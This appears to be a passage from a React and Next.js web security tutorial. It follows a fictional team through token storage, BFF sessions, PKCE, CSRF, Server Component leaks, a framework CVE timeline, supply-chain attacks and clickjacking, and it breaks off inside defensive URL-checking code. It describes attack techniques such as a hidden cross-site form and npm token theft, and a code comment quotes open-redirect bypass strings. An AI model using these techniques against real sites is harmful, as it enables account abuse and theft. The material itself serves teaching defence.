"In memory sounds safe," says Mohan. "But if creators must sign in again after every reload, they'll call me."

"Then go one row down," says Karan. "The cookie survives a reload, and no script can read it. The price is in the last column: we have to think about CSRF."

JavaScript cannot read an `HttpOnly` cookie at all. Add `Secure` (HTTPS only) and `SameSite=Lax` or `Strict`. Also use the `__Host-` name prefix. It forces `Secure`, `Path=/` and no `Domain`, so a subdomain cannot replace it.

> **Aha!** Be clear about what `HttpOnly` gives you. If an attacker runs script in your page, they can still make requests **from that page** while the tab is open, and the browser adds the cookie. What they *cannot* do is **steal** the login and use it from their own server for days. Where you store tokens does not stop XSS. It decides how much damage (the **blast radius**) happens after XSS. Act 2's dependency got 6,800 long-lived tokens. With cookies it would have got nothing it could take away.

**A real-life worked example: Act 2 with each storage choice.** Same package, same 46 hours, same 6,800 creators.

- With `localStorage`, it took 6,800 tokens that worked from anywhere until they expired or were cancelled.
- In memory, it would have had to intercept `fetch` in open tabs.
- With an `HttpOnly` session cookie, there was nothing to take.

> **Boundary check:** `HttpOnly` does not stop an XSS from acting **inside** the session. Also, refresh tokens (used to get new tokens) matter more than access tokens. A stolen refresh token can make new access tokens for its whole life (see [refresh tokens: rotation and reuse detection](#sec-oauth-flows/h-refresh-tokens-rotation-and-reuse-detection)).

**Edge cases and exceptions:**

- **Each cookie holds about 4 KB** in common browsers. Large access tokens do not fit. This is one more reason to keep a session ID in the cookie and the tokens on the server.
- **Different sites break cookies.** If the API is on another registered domain, browsers that block third-party cookies will not send them. Put the BFF on the app's own site.

### The BFF pattern: tokens never reach the browser

**In plain English:** a small server that you own keeps the keys. The browser gets only a ticket that means "this is me again".

**The everyday analogy:** a hotel helper keeps your theatre tickets and shows them at the door for you. Your room card is useless outside the hotel. But if the helper (the BFF or its session store) is down, nobody gets in.

A **backend-for-frontend (BFF)** is a small server that belongs to one frontend. For security, its job is to be the OAuth client (the app that does the sign-in), so the browser does not have to be:
1. The BFF runs the sign-in with the identity provider (the login service) as a **confidential client**. It has a secret, or better, a certificate or federated credential.
2. It keeps the access and refresh tokens **on the server**, in a session store.
3. It gives the browser only a random **session ID**, with no meaning inside it, in an `HttpOnly` cookie.
4. When the browser calls `/api/bff/...`, the BFF finds the session and calls the real API with the access token.

```mermaid
sequenceDiagram
  participant B as Browser
  participant F as Next.js BFF
  participant E as Entra ID
  participant A as PulseStream API
  B->>F: GET /api/auth/login
  F-->>B: redirect to Entra with code_challenge, state and nonce
  B->>E: user signs in
  E-->>B: redirect to /api/auth/callback with a one-time code
  B->>F: GET /api/auth/callback
  F->>E: exchange code plus code_verifier plus client credential
  E-->>F: access, refresh and ID tokens
  F->>F: store tokens server-side under a random session id
  F-->>B: session cookie, HttpOnly, Secure, SameSite=Lax
  B->>F: GET /api/bff/drops/42 with the cookie only
  F->>A: same call with a Bearer access token
  A-->>F: JSON
  F-->>B: JSON, and no token ever reaches the browser
```

At PulseStream, the **Next.js server is the BFF** for PulseStream Web, and Vivek owns it. PulseBoard, the Vite SPA, gets the same safety from **Static Web Apps' built-in sign-in**. SWA runs the sign-in and keeps the session in its own cookie.

It passes the user's identity to the linked backend in the `x-ms-client-principal` header ([Chapter 16](#react-azure-deploy) has the settings). The bigger picture, with API Management and Front Door, is in [Gateways and BFF](#services-gateways).

**A real-life worked example: Raju follows Priya.**

1. His browser sends `POST /api/bff/me/follows` with only the `__Host-ps_session` cookie.
2. The BFF finds the session, adds `Authorization: Bearer` and calls Amit's API.
3. The browser gets back `{ following: true }` with `Cache-Control: private, no-store`.

A script in the page could read the answer, and nothing else.

> **Boundary check:** a BFF stops token theft. It does not fix XSS. The costs are one more step for each call, a session store to run, and server-side refresh that you must get right. For example, when the session store stops, Raju can't follow Priya until it's back.

**Edge cases and exceptions:**

- **Two refreshes at once.** Two requests see an expired token and both refresh it. With rotation (a new refresh token each time), the second fails. Allow one refresh per session at a time, and let the other request wait.
- **Logout must happen on the server.** Delete the session and cancel the refresh token where the provider allows it. Deleting the cookie is not enough.

### OIDC with PKCE, and where MSAL React fits

**In plain English:** PKCE makes sure that only the app that started a sign-in can finish it, even if someone takes the one-time code on the way back.

**The everyday analogy:** a parcel at the post office with your own lock on it. A thief with the pickup slip (the code) still has no key (the verifier). The lock protects only the code while it travels, not the tokens you get later.

**OpenID Connect (OIDC)** is the sign-in layer on top of OAuth 2.0. The modern flow for every client, browser or server, is the **authorization code flow with PKCE** (Proof Key for Code Exchange, said "pixie"):
1. The client makes a random secret, the **code verifier**. With the sign-in redirect it sends only its SHA-256 hash, the **code challenge**.
2. The identity provider returns a short-lived **authorization code**.
3. The client swaps the code *and the original verifier* for tokens.

If someone captures the code, it is useless without the verifier. The old **implicit flow**, which put tokens directly in the URL after `#`, is deprecated. Do not use it in new apps.

For a pure SPA without a BFF, Microsoft's library is **MSAL React** (`@azure/msal-react`, built on `@azure/msal-browser`). It does auth code + PKCE with Microsoft Entra ID. It keeps tokens in `sessionStorage` by default (you can change this).

It gives you hooks like `useMsal` and `useIsAuthenticated`. Entra also gives SPAs refresh tokens that live only a short time (24 hours at the time of writing; check Microsoft Learn). Package versions and settings change, so check the current MSAL docs before you copy any setup.

When is MSAL in the browser fine? Internal tools, low-risk read-only apps, and apps where a BFF is truly impossible. For a public app with checkout and payouts, the BFF is better.

An XSS bug then means "the attacker can act while the tab is open". It does not mean "the attacker leaves with a token".

**A real-life worked example: a stolen code.** A browser extension copies the `code` from the callback URL. It tries to reach the token endpoint before the BFF. Both have the code. Only the BFF has the verifier, in the pending login cookie. The thief gets `invalid_grant`. The full walk-through is in [Authorization Code with PKCE, step by step](#sec-oauth-flows/h-authorization-code-with-pkce-step-by-step).

> **Boundary check:** PKCE does not replace `state` (which stops login CSRF) or the ID token's `nonce` (which stops ID tokens being used again). The BFF uses all three.

**Edge cases and exceptions:**

- **Two tabs signing in at once** replace the one pending login cookie, so one fails with `state`. If this matters, put `state` in the cookie name.
- **Clock differences** make valid ID tokens look expired. Keep servers on network time, and let `jose`'s clock tolerance cover a few seconds.

> **Mini-challenge:** The pending login cookie uses `SameSite=Lax`. Vivek suggests `Strict` "for extra safety". What breaks?

<details><summary>Answer</summary>

Every sign-in breaks. Returning from Entra is a full page move from another site. `Strict` cookies are not sent on any request from another site. So the callback finds no pending login and fails with "missing". `Lax` is sent on full page `GET` moves, which is exactly this case.

</details>

### CSRF, SameSite and Server Actions

**In plain English:** the browser sends cookies automatically. So another website can make the user's browser send you a request the user never wanted.

**The everyday analogy:** a loyal assistant puts your company badge on every letter sent to your company, whoever wrote it. `SameSite` makes them check the sender. But they only look at the registered domain. So a letter from a sister subdomain still looks like it is from home.

"We moved the login into a cookie to be safer," says Rohan. "And now we have a new problem?"

"An old one," says Vivek. "No script can read the cookie. But the browser adds it by itself. If we set no rules, it does that even when another site started the request."

That is **cross-site request forgery (CSRF)**: another website makes the victim's browser send a request to *your* site, and the browser adds your cookies. Think of a hidden form on `evil.example` that submits `POST /api/follow` by itself.

The defences, strongest first:
1. **`SameSite` cookies.** `Lax` (the default in modern browsers for cookies without the setting) is not sent on cross-site `POST`s, iframes or `fetch` calls. It is sent only on full page `GET` moves. `Strict` is never sent cross-site.
2. **Check the `Origin` header** on every request that changes data. Browsers set it on cross-origin requests and on all `POST`s, and page scripts cannot fake it.
3. **Never change data on `GET`.** `Lax` cookies *are* sent on full page `GET` moves.
4. **Require a custom header or a JSON content type** for APIs. Forms from other sites can send neither without a CORS preflight (a permission check first), which your server refuses.
5. **Synchronizer tokens** (classic CSRF tokens), mainly for old style form posts.

**Server Actions.** Inside, a Server Action is an HTTP `POST` endpoint. The Next.js data security guide says Next.js allows only `POST` for them. It **compares the `Origin` header with the `Host` (or `X-Forwarded-Host`) header** and stops the request if they differ.

Behind a reverse proxy where they differ, you list trusted hosts in `serverActions.allowedOrigins` (under `experimental` at the time of writing). Check the docs for your version. That covers CSRF.

It does **not** cover login or permission checks. Anyone can call your action directly with any arguments.

**A real-life worked example: a fake Follow.** A page on `evil.example` submits a hidden form to `POST /api/bff/me/follows` by itself.

- The `Lax` cookie is not sent, so the BFF answers 401.
- If an old browser sent it anyway, `Origin: https://evil.example` fails `sameOrigin`: 403.
- If the form came from a subdomain with user content, the cookie *is* sent (same site), but the `Origin` check still says 403.

The last case is why you keep the check. More in [CSRF and SameSite](#sec-owasp-web-api/h-6-csrf-and-samesite-requests-the-user-never-meant).

> **Boundary check:** `SameSite` is about the site, not the origin. So anything on a subdomain gets past it. Set it clearly yourself: browser defaults for cookies without it have had short exceptions (check current browser docs).

**Edge cases and exceptions:**

- **Data changes on `GET`**, like a one-click `/unsubscribe?id=` link. Use `POST` after a confirmation page.
- **Endpoints that accept `text/plain`.** A form on another site can send it without a preflight. Require `application/json`.

### RSC-specific security: the boundary is a network

**In plain English:** a Server Component and the Client Component it renders may be in the same folder. But between them is the internet. Anything sent down can be read. Anything sent up can be faked.

**The everyday analogy:** the serving window between a restaurant kitchen and the dining room. Whatever you put on it leaves the kitchen, and any slip that comes back might be faked. A waiter at least knows which table a slip came from. A Server Function sees only bytes.

Server Components blur the line between frontend and backend in your *code*. In *reality*, the line is sharper than ever. It is a network boundary, and the attacker is on the client side of it.

```mermaid
flowchart LR
  subgraph Server["Server: trusted"]
    Secrets["Secrets<br/>Key Vault"]
    DAL["Data access layer<br/>server-only"]
    SC["Server Component"]
    SF["Server Function<br/>use server"]
  end
  subgraph Client["Browser: untrusted"]
    CC["Client Component"]
  end
  Secrets --> DAL
  DAL --> SC
  SC -->|"props are serialised: send DTOs only"| CC
  CC -->|"arguments arrive as a POST: validate and authorise"| SF
  SF --> DAL
```

Four rules:

1. **Keep secrets on the server.** Environment variables without the `NEXT_PUBLIC_` prefix stay on the server. Put `import "server-only"` at the top of any module that uses secrets or the database. If a Client Component imports it, even indirectly, the **build fails**. So a silent leak becomes a failed build.

2. **Never trust Server Function arguments.** `"use server"` turns a function into a public endpoint. TypeScript types do not exist while the app runs. The attacker can send text where you expected a number, another creator's ID, or a 50 MB bio.
   - Check every argument with **Zod**.
   - **Authenticate** the caller (who are you?).
   - **Authorise this action on this object** (may you do it?). This stops IDOR (insecure direct object reference): "user 17 edits creator 42's bio because they changed the ID".

3. **Do not leak data through props.** Everything you pass from a Server Component to a Client Component goes into the page payload. You can see it in DevTools. Say you pass the whole `creator` row because the component "only uses the name". Then you send the email, payout account and internal flags to every viewer. Build a **DTO** (data transfer object: a small object with only the needed fields) in a **data access layer**, as the Next.js docs advise.

4. **Taint as a seat belt.** React has **experimental** taint APIs (they mark data as not to be sent). `experimental_taintObjectReference` means this object must never go to the client. `experimental_taintUniqueValue` means this exact value, such as a token, must never go. Next.js turns them on with `experimental.taint`. They are experimental and only catch *direct* passing. So treat them as a seat belt, not as brakes.

> **Watch out!** Next.js encrypts the variables that a Server Action captures before it sends them to the client. This protects against accidental leaks. It is not a permission check. Check permissions inside the action every time.

**A real-life worked example: Priya's profile, two ways.**

- Pass the whole `creator` row: all 8 fields, including `email`, `payoutAccountId` and `ownerUserId`, go into the page payload for every viewer. So does every column the API adds next year.
- Pass `PublicCreatorDTO`: exactly 4 fields go: `id`, `handle`, `displayName`, `bioHtml`. A new field can leak only through a reviewed change to the DTO.

> **Boundary check:** `server-only` catches **imports**, not **data**. A Server Component can still pass a secret as a prop. For example, Priya's `payoutAccountId` can go down to every viewer, and the build stays green. Taint catches only what you registered. The reviewed DTO is the real control.

**Edge cases and exceptions:**

- **`"use server"` at the top of a file** makes every exported async function a public endpoint, including helpers. Keep helpers in a separate `server-only` module.
- **Return values leak too.** An action that returns the whole saved record sends it to the browser. Return a status and the fields the UI needs.

> **Mini-challenge:** Rohan writes `deleteComment(commentId: string)`. It calls `requireUser()`, checks the ID with `z.uuid()` and deletes. Swati's review blocks it. Why?

<details><summary>Answer</summary>

It checks who the user is and that the ID is valid, but never **authorises**. Any signed-in viewer can delete any comment by sending its ID. This is an IDOR. Check that this user wrote the comment, owns the Drop or is staff. The Security track calls it [BOLA and IDOR](#sec-owasp-web-api/h-1-bola-and-idor-is-this-object-yours).

</details>

### React2Shell: what the advisory taught

**In plain English:** a flaw in the code that reads Server Function requests let a specially made request run code on the server. PulseStream did not write that code, but it shipped it.

**The everyday analogy:** a car part recall (the maker calls back cars) for a part from a supplier your car manual never names. Only the garage (the framework) can say if your car has it. But a recall gives you weeks. For a CVSS 10 in a popular framework, expect automatic attack scans within hours.

This is the real timeline, with nothing added:

| Date | Event |
|---|---|
| 3 Dec 2025 | **CVE-2025-55182** published. CVSS 10.0. Remote code execution with no login through Server Function endpoints. Affects `react-server-dom-webpack`, `-parcel` and `-turbopack` in 19.0, 19.1.0–19.1.1 and 19.2.0, and frameworks that include them, including Next.js 15 and 16. First fixes: 19.0.1, 19.1.2, 19.2.1. |
| 11 Dec 2025 | More warnings: **CVE-2025-55184** and **CVE-2025-67779** (denial of service), **CVE-2025-55183** (source code leak). The first patched versions still had these problems, so the safe minimum moved. |
| 26 Jan 2026 | **CVE-2026-23864** (denial of service). |
| Safe minimums | Patched: **19.0.4, 19.1.5, 19.2.4** and later releases. |

The lessons:
- **Your framework includes React's server packages.** Your `package.json` will not show them. Your `npm ls` might not show them either. The framework's warning and version are what count.
- **Patch and release fast.** A fix in `node_modules` protects nobody until it runs in production.
- **A WAF rule is only temporary.** It gives you hours while you patch, and attackers try to get around it.
- **Patch day is not one day.** Big warnings attract researchers, and more warnings follow. Plan for three urgent patches, not one.
- **Keep an SBOM and dependency alerts.** Then "are we affected?" takes minutes, not an urgent meeting.

PulseStream now does this practice routine for every critical warning:

```mermaid
flowchart LR
  A["1 Inventory<br/>SBOM and lockfiles"] --> B["2 Patch<br/>framework and RSC packages"]
  B --> C["3 Redeploy<br/>staging first, then production"]
  A -.->|"in parallel"| W["Stopgap<br/>WAF rule at Azure Front Door"]
  C --> D["4 Verify<br/>version endpoint and SBOM diff"]
  W -.-> D
  D --> R["5 Remove stopgap<br/>only after verifying"]
  R --> PM["6 Post-mortem<br/>and watch for follow-ups"]
```

**A real-life worked example: why finding the apps took 35 minutes.** For all three apps, `package.json` and `npm ls react-server-dom-webpack` said "not here". Only the `next` entry in each lockfile told the truth. PulseStream Web and the microsite were affected, and PulseBoard had no `next` at all. With an SBOM for each build, that is one search. The warning was read at 08:55 and the fix checked at 11:30: 2 hours 35 minutes, and 35 of them were spent finding out.

> **Boundary check:** "we do not write Server Functions" was not safe. The React warning said that apps that support Server Components could be open to attack without any of their own. And "patched" is only true on one date. The safe minimum moved twice.

**Edge cases and exceptions:**

- **Old versions still running.** Slots or revisions kept for rollback may still serve the unsafe build. Check every live one, then turn off the old ones.
- **Forgotten apps.** The small sign-up site was nearly missed. Keep a list of apps with owners, including previews and demos.

### Supply chain: node_modules is part of your page

**In plain English:** every package you install, and every package *it* installs, runs in your users' browsers with the power of your page. So updating them is a security decision.

**The everyday analogy:** a restaurant trusts its flour mill, the mill's farmer and the farmer's seed supplier. When the mill changes its farmer, someone signs a delivery note. A new version of an indirect npm package appears only as 1,400 lockfile lines that nobody reads.

"But I only added a date picker," says Rohan.

"And the date picker was fine," says Manoj. "The colour package sat five levels below something else. Your install only moved it to a newer version."

Nobody in the room had ever heard its name. That is normal. A typical React app ships code from hundreds of packages written by thousands of people you have never met. Each one has a key to the shared flat. Here is the Act 2 attack as a chain, with the defence that breaks each link:

```mermaid
flowchart TB
  a["npm install regenerates<br/>the lockfile"] --> b["A transitive package moves to a<br/>poisoned patch inside its range"]
  b --> c["Bundled into the vendor chunk<br/>runs from your own origin"]
  c --> d["Reads tokens from localStorage"]
  d --> e["Sends them to an unknown host"]
  f1["npm ci and reviewed<br/>lockfile diffs"] -.->|"stops"| a
  f2["A cooldown before<br/>adopting new releases"] -.->|"stops"| b
  f3["BFF or HttpOnly cookie<br/>no token in JavaScript"] -.->|"stops"| d
  f4["Enforcing CSP<br/>connect-src"] -.->|"stops"| e
```

The good habits that matter:

- **Commit the lockfile, and install with `npm ci`** in CI. `npm ci` installs exactly what the lockfile says. It fails if `package.json` and the lockfile do not agree. `npm install` may quietly move versions within their ranges, which is exactly what happened in Act 2.
- **Review lockfile changes** like code. Tools such as GitHub's dependency review action show a summary in the pull request: new packages, new versions and known security flaws.
- **Fix versions and wait.** Use exact versions for important runtime dependencies. Let Renovate or Dependabot propose updates. Give new releases a few days to "cool down" before you use them (Renovate's `minimumReleaseAge`, Dependabot's `cooldown` option; check each tool's docs). The registry usually finds and removes most harmful releases within hours or days.
- **Check where packages come from.** `npm audit signatures` checks registry signatures and provenance (proof of where a package was built) for installed packages. When you publish your own packages, use `npm publish --provenance` from CI.
- **Create an SBOM** (software bill of materials: a list of all parts) for every build, for example with `npm sbom --sbom-format cyclonedx`. Keep it with the release. During an incident, you search SBOMs and do not guess.
- **Treat install scripts as running code.** `preinstall` and `postinstall` scripts run on your CI machines and laptops with your passwords and keys. Consider `ignore-scripts=true` and allow only the few packages that really need a build step. pnpm 10 and later skips dependency install scripts by default unless you approve them; check your package manager's docs.
- **Fewer dependencies.** A package you *do not* add cannot be poisoned. Before you add a small 3-line helper package, write the 3 lines.
- **Scripts from other companies' CDNs** need Subresource Integrity (`integrity="sha384-..."`, a fingerprint check) and a CSP entry. Better still, host them yourself.

**A real-life worked example: Act 2 against today's controls.**

- `npm ci` alone would not have helped: Rohan's committed lockfile already held the bad version.
- Dependency review would probably help: a colour library changing in a date picker pull request stands out.
- A five-day cooldown would have covered Dependabot's pull requests. It covers an `npm install` run by hand only if the package manager enforces a minimum release age (check yours).
- No token in JavaScript, or a blocking `connect-src`, would each have made the theft useless.

> **Boundary check:** these controls slow new attacks. They miss a package that behaves well for months and then turns bad. Provenance is like the stamp on a parcel. It proves **where** a package was built, not that its code is safe.

**Edge cases and exceptions:**

- **Git and tarball dependencies** (packages taken straight from code or a zip file) skip registry signatures and provenance. Block them unless there is a written reason.
- **`npm audit` knows only reported problems.** A brand new harmful release has no warning yet. That is what cooldowns and review are for.

### Clickjacking, open redirects and the other headers

**In plain English:** do not let other sites put your page inside theirs, where they can hide it under something else.

**The everyday analogy:** someone puts a clear sheet over a contract, so you think you are signing a birthday card. The click is real and lands on your real page, so your server sees nothing strange.

**Clickjacking** means an attacker loads your page in an invisible iframe over a fake "Claim your prize" button. So the victim's click really lands on *your* "Buy now". The fix is CSP `frame-ancestors 'none'` (or `'self'`). The older `X-Frame-Options: DENY` header does the same for older browsers. You can send both.

Other headers worth sending on every response:

| Header | Value at PulseStream | Why |
|---|---|---|
| `Strict-Transport-Security` | `max-age=63072000; includeSubDomains; preload` | HTTPS only, even when someone types `http://` |
| `X-Content-Type-Options` | `nosniff` | Stops the browser guessing that a text file is a script |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | Does not leak full URLs (with tokens or IDs) to other sites |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=()` | Turns off powerful browser features the app does not use |
| `Cross-Origin-Opener-Policy` | `same-origin` | Separates your window from pop-ups you open |

OWASP has very good guides: the XSS Prevention, CSRF Prevention, Content Security Policy and Unvalidated Redirects cheat sheets, the npm Security cheat sheet, and the OWASP Top 10.

**A real-life worked example: the framed checkout.** A scam page puts PulseStream's checkout in a frame with zero opacity (fully see-through), over a "Spin the wheel" button. With `frame-ancestors 'none'`, the browser refuses to show it. The victim sees an empty box and wins nothing, which is the right prize.

> **Boundary check:** `frame-ancestors` works only as a response header. Browsers ignore it in a `meta` tag. It stops others from framing you, not risky frames that *you* add. Those need `sandbox` and a tight `frame-src`.

## Trade-offs and anti-patterns

No single defence is enough, and each one costs something. In the next three tables, read the row "When NOT to use" first.

### Rich text strategies

"I want bold text and links back in the bios," says Simran. "Which column is mine?"

"The old bios are HTML already, so we clean them. That's the last column," says Karan. "For the next new feature, we start in the middle. Then we never store HTML at all."
| | Plain text | Structured format (Markdown subset, editor JSON) | Sanitised HTML |
|---|---|---|---|
| **Why** | No HTML risk | Rich formatting, rendered by React | Old content, formatting like email |
| **When to use** | Names, comments, most bios | New rich text features | Importing existing HTML, content from a CMS (content management system) |
| **When NOT to use** | Creators need links and bold text | You must accept HTML pasted from other tools | You control the editor (use a structured format) |
| **Pros** | Simple, fast, safe | React escapes everything; works on mobile too | Flexible |
| **Cons** | No formatting | You write a renderer | A constant race with the parser; needs updates and two cleanings |

### CSP strategies

"Strongest protection," reads Swati. "So why don't we take the middle column everywhere?"

"Because a nonce is new for every response," says Ritu. "Then I can't keep the finished HTML at the edge any more. Every page is built again for every visitor."

For example, PulseBoard is only static files. There, `'self'` without inline scripts is enough.
| | Allow-list of hosts | Strict CSP with nonces | Hash-based (static) |
|---|---|---|---|
| **Why** | Easy to write | Strongest protection against added scripts | Strong protection without a server for each request |
| **When to use** | A starting point, `connect-src` and `img-src` | Server-rendered apps (Next.js dynamic pages) | Static SPAs with a few known inline scripts, Next.js SRI (experimental) |
| **When NOT to use** | As your only `script-src` defence (allowed CDNs also host scripts attackers can use) | Fully static pages, or pages cached at the edge | Pages whose inline scripts change often |
| **Pros** | Easy to read | Blocks added inline scripts, works with `'strict-dynamic'` | Can be cached, no cost at run time |
| **Cons** | Easy to get around through allowed hosts | Forces dynamic rendering, no CDN caching of HTML | Every inline change needs a new hash |

### Token storage and session architecture

| | SPA + MSAL, tokens in browser storage | BFF with HttpOnly session cookie | Static Web Apps built-in auth |
|---|---|---|---|
| **Why** | No server needed | Tokens never reach JavaScript | Cookie session without writing a BFF |
| **When to use** | Internal tools, low-risk apps | Public apps, payments, PII (personal data) | Vite SPAs on SWA with a linked backend |
| **When NOT to use** | Checkout, payouts, valuable accounts | Purely static sites with no server at all | When you need fine control of tokens, or many backend APIs |
| **Pros** | Simple to release | Smallest damage; refresh and cancel on the server | Managed for you, set up in JSON |
| **Cons** | XSS = token theft | A server to run and scale; you must handle CSRF | Tied to one platform, fewer settings (check the docs for limits) |

The same options on two scales, from the storage table earlier in the chapter. The positions are opinions:

```mermaid
quadrantChart
  title Where the credential lives
  x-axis Readable by page scripts --> Never in JavaScript
  y-axis No server of your own --> A server to run
  quadrant-1 Smallest blast radius
  quadrant-2 Server cost, tokens still exposed
  quadrant-3 Simple, XSS steals tokens
  quadrant-4 Managed by the platform
  localStorage token: [0.08, 0.12]
  sessionStorage token: [0.18, 0.1]
  In memory token: [0.35, 0.18]
  SWA built-in auth: [0.82, 0.3]
  BFF session cookie: [0.9, 0.85]
```

### Common mistakes

- **Regex "sanitisers".** Rohan's `/<script.*?<\/script>/` is the classic case. Use DOMPurify with an allow-list.
- **Cleaning only in the browser.** The iOS app, emails and search results show the same bio. Clean on save too.
- **`href={user.url}` without a protocol check.**
- **Spreading parsed JSON as props**, especially "component settings" from a CMS.
- **`'unsafe-inline'` in `script-src`** "to make the CSP work". It turns most of the CSP off.
- **Report-Only forever.** Give the switch to blocking mode an owner and a date.
- **Tokens in `localStorage`** "so tabs share the login".
- **Trusting `"use server"` arguments** because "our UI only sends valid IDs".
- **Passing whole database rows** to Client Components.
- **`npm install` in CI**, or committing rebuilt lockfiles without reading the changes.
- **Patching `package.json` but not releasing**, or releasing only one of three apps.
- **Keeping the temporary WAF rule as the fix.**

> **Mini-challenge:** Mohan wants creators to paste HTML from their newsletter tool into a "pinned announcement" on PulseBoard, a static SPA. Choose a rich text method and a CSP method, and say what you would refuse.

<details><summary>Answer</summary>

Pasted HTML from another tool is the right case for sanitised HTML. Use DOMPurify with the shared allow-list, on save in the linked API and on render through `SafeRichText`. CSP stays `'self'` with no inline scripts. Refuse `style` in the allow-list, and any "just this once" `'unsafe-inline'`.

</details>

> **Legacy vs modern:** Create React App put a small piece of code inline in `index.html`. That broke strict CSP unless you set `INLINE_RUNTIME_CHUNK=false`. Vite's build has no inline scripts by default. Class components that set `this.el.innerHTML` in `componentDidMount` caused many DOM XSS bugs. The modern version, a ref plus `innerHTML`, is just as dangerous. Higher-order components that passed on all props (`{...this.props}`) without checks also often passed on an attacker's props.

> **Legacy vs modern:** Do you know the Angular track? Angular **sanitises** values bound to `[innerHTML]` by default and supports Trusted Types. React does not sanitise `dangerouslySetInnerHTML` at all: it trusts you. Vue's `v-html` and Svelte's `{@html}` behave like React here. They escape normal text the same way React does.

**How to choose.**

- Show text, not HTML, whenever you can.
- If you must show HTML, clean it on save and on render with an allow-list.
- Check every user URL by protocol and every redirect by origin.
- Use a strict CSP (nonces for server-rendered pages, `'self'` plus hashes for static SPAs) with a tight `connect-src`. Add Trusted Types when your dependencies allow it.
- Keep tokens out of JavaScript with a BFF or the platform's sign-in.
- Check input and permission on every Server Function call.
- Treat every dependency update and framework warning as a change to production.

## The production code

Every defence from above comes back here as a file you can follow.

> [!IMPORTANT]
> Inside every Server Action, check the user, check the input and check permission for that object.

All code targets React 19.3, TypeScript in strict mode and either Vite 8 (PulseBoard) or Next.js 16.4.x (PulseStream Web, use the latest patch). Library APIs marked "shape only" change between versions: check their docs.

> **Aha!** There is no `React.FC` anywhere in this track. Writing prop types on the function parameter is simpler. It works the same for generic components. It also does not add an automatic `children` prop (older versions of the types did). So we type props directly.

### 1. One sanitiser config, used everywhere

```ts
// src/security/sanitize.ts  (PulseBoard, Vite SPA: runs in the browser)
import DOMPurify, { type Config } from "dompurify"; // types ship with DOMPurify 3.2+

// Allow-list: everything not listed here is removed.
export const RICH_TEXT_CONFIG = {
  ALLOWED_TAGS: ["p", "br", "strong", "b", "em", "i", "u", "s", "a", "ul", "ol", "li", "blockquote", "code"],
  ALLOWED_ATTR: ["href", "title"],
  ALLOW_DATA_ATTR: false,
  // Only absolute http(s) and mailto links survive.
  ALLOWED_URI_REGEXP: /^(?:https?:|mailto:)/i,
} satisfies Config;

// A dedicated instance, so our hook doesn't affect other DOMPurify users in the bundle.
const purify = DOMPurify(window);

purify.addHook("afterSanitizeAttributes", (node) => {
  if (node.tagName === "A") {
    // User links open in a new tab, can't reach window.opener, and pass no SEO credit.
    node.setAttribute("target", "_blank");
    node.setAttribute("rel", "noopener noreferrer nofollow ugc");
  }
});

export function sanitizeRichText(dirty: string): string {
  return purify.sanitize(dirty, RICH_TEXT_CONFIG);
}

// Under an enforcing Trusted Types CSP, return TrustedHTML instead of a string.
// Shape only: check the DOMPurify docs and the React 19.3 notes on Trusted Types.
export function sanitizeRichTextTrusted(dirty: string) {
  return purify.sanitize(dirty, { ...RICH_TEXT_CONFIG, RETURN_TRUSTED_TYPE: true });
}
```

### 2. SafeRichText: the only place PulseBoard may render HTML

```tsx
// src/security/SafeRichText.tsx
import { useMemo } from "react";
import { sanitizeRichText } from "./sanitize";

type SafeRichTextProps = {
  html: string;
  as?: "div" | "section" | "article";
  className?: string;
  maxLength?: number;
};

export function SafeRichText({ html, as: Tag = "div", className, maxLength = 20_000 }: SafeRichTextProps) {
  // Sanitising parses HTML, so memoise it. With React Compiler on, plain code works too.
  const clean = useMemo(
    () => (html.length > maxLength ? "" : sanitizeRichText(html)),
    [html, maxLength],
  );

  // This is the ONE allowed use of dangerouslySetInnerHTML (enforced by lint, see guardrails).
  return <Tag className={className} dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

```tsx
// src/features/profile/CreatorBio.tsx
import { SafeRichText } from "../../security/SafeRichText";

type CreatorBioProps = { bioHtml: string };

export function CreatorBio({ bioHtml }: CreatorBioProps) {
  return <SafeRichText as="section" className="creator-bio" html={bioHtml} />;
}
```

### 3. Sanitising on the server (PulseStream Web)

Server Components render on Node.js, where there is no `window`. Give DOMPurify a DOM from jsdom, and share the allow-list.

```ts
// lib/sanitize.server.ts  (Next.js 16)
import "server-only";
import createDOMPurify from "dompurify";
import { JSDOM } from "jsdom";

const { window } = new JSDOM("");
const purify = createDOMPurify(window);

purify.addHook("afterSanitizeAttributes", (node) => {
  if (node.tagName === "A") {
    node.setAttribute("target", "_blank");
    node.setAttribute("rel", "noopener noreferrer nofollow ugc");
  }
});

const RICH_TEXT_CONFIG = {
  ALLOWED_TAGS: ["p", "br", "strong", "b", "em", "i", "u", "s", "a", "ul", "ol", "li", "blockquote", "code"],
  ALLOWED_ATTR: ["href", "title"],
  ALLOW_DATA_ATTR: false,
  ALLOWED_URI_REGEXP: /^(?:https?:|mailto:)/i,
};

export function sanitizeRichTextOnServer(dirty: string): string {
  return purify.sanitize(dirty, RICH_TEXT_CONFIG);
}
```

```tsx
// app/creators/[handle]/CreatorBio.tsx  (Server Component: sanitises on render, too)
import { sanitizeRichTextOnServer } from "@/lib/sanitize.server";

type CreatorBioProps = { bioHtml: string };

export function CreatorBio({ bioHtml }: CreatorBioProps) {
  const clean = sanitizeRichTextOnServer(bioHtml);
  return <section className="creator-bio" dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

> **Watch out!** Keep the two allow-lists the same. In PulseStream's monorepo (one repository for many projects) the settings are in a shared package (see [Chapter 17](#react-architecture)). They are copied here only so each block works alone.

### 4. URL checks: links and redirects

```ts
// src/security/safeUrl.ts  (shared by both apps)
const LINK_PROTOCOLS: ReadonlySet<string> = new Set(["https:", "http:", "mailto:"]);

export type UrlCheck =
  | { ok: true; url: URL }
  | { ok: false; reason: "empty" | "unparseable" | "protocol" };

/** For links to OTHER sites that users typed (creator website, shop link). */
export function checkExternalUrl(input: string | null | undefined): UrlCheck {
  const raw = input?.trim();
  if (!raw) return { ok: false, reason: "empty" };

  let url: URL;
  try {
    // The URL parser strips tabs and newlines and normalises case, like the browser does.
    url = new URL(raw);
  } catch {
    return { ok: false, reason: "unparseable" };
  }
  if (!LINK_PROTOCOLS.has(url.protocol)) return { ok: false, reason: "protocol" };
  return { ok: true, url };
}

const INTERNAL_BASE = "https://pulsestream.invalid";

/** For ?returnTo= style redirects: only paths on OUR origin are allowed. */
export function safeRedirectPath(input: string | null | undefined, fallback = "/"): string {
  if (!input || !input.startsWith("/")) return fallback;
  // "//evil.example" and "/\evil.example" both resolve to another host.
